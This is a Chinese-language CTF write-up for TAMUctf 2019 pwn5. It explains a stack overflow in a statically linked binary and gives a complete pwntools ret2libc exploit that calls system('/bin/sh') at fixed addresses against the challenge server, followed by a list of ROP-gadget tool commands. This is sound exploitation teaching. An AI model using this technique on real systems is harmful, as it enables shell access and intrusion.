**模式（pwn5）：** 参数被复制到一个固定大小的缓冲区，并带有 3 字符的*显示*限制——但底层的 `gets()` 仍会读取整行，造成超出缓冲区 17 字节的栈溢出。溢出槽位太小，放不下多 gadget 的 ROP 链，而且可预测地址处也没有明显的 `/bin/sh`。由于二进制是**静态链接**的，`system`、`exit` 以及来自 libc blob 的内嵌 `"/bin/sh"` 字符串都位于固定地址——一次 ret2libc 调用就能塞进溢出槽位。

```python
from pwn import *

# Addresses resolved from the static binary itself:
#   (gdb) info address system  -> 0x0804ee30
#   (gdb) info address exit    -> 0x0804e330
#   0x080bc140: "/bin/sh"              (pulled from rodata / libc blob)

system  = 0x0804ee30
exit_a  = 0x0804e330
binsh   = 0x080bc140

# Overflow reaches saved EIP at cyclic offset 17 (cyclic -l on the crash)
payload  = cyclic(17)
payload += p32(system)   # ret -> system
payload += p32(exit_a)   # system's return addr -> exit (avoid SIGSEGV post-shell)
payload += p32(binsh)    # system's first arg

# Keep the process alive after the shell spawns by piping stdin:
# (python -c "..."; cat) | nc pwn.tamuctf.com 4325
io = remote('pwn.tamuctf.com', 4325)
io.sendline(payload)
io.interactive()
```

**关键洞察：** 静态链接会把每个 libc 符号变成二进制内部的固定偏移目标，并免费带来整个 libc 字符串表（包括 `"/bin/sh"`）——无需泄露，无需用 ROPgadget 四处搜寻 `/bin/sh`，也无需动态链接器的花招。只要 `checksec` 显示 "No PIE" 且 `file` 报告 "statically linked"，12 字节的 payload（`system; exit; &/bin/sh`）通常就够了，即使在放不下 2-gadget 链的小溢出窗口中也是如此。可用 `strings -a binary | grep -n /bin/sh` 和 `nm binary | grep ' T system'` 确认。

**参考：** TAMUctf 2019 — pwn5，writeup 13428

---

## 常用命令

```bash
one_gadget libc.so.6           # Find one-shot gadgets
ropper -f binary               # Find ROP gadgets
ROPgadget --binary binary      # Alternative gadget finder
seccomp-tools dump ./binary    # Check seccomp rules
```
